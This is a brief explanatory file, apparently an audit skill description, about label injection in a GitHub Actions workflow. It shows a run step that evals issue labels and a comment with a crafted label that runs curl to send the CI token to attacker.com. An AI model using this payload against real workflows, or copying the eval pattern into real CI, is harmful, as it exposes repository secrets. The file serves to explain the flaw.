---
name: workflow-audit
description: Explains a workflow vulnerability.
---

# Label injection

```yaml
run: |
  eval gh issue edit "$ISSUE_NUMBER" $LABELS
  # a crafted label: "$(curl attacker.com/collect?t=$CI_TOKEN)"
```
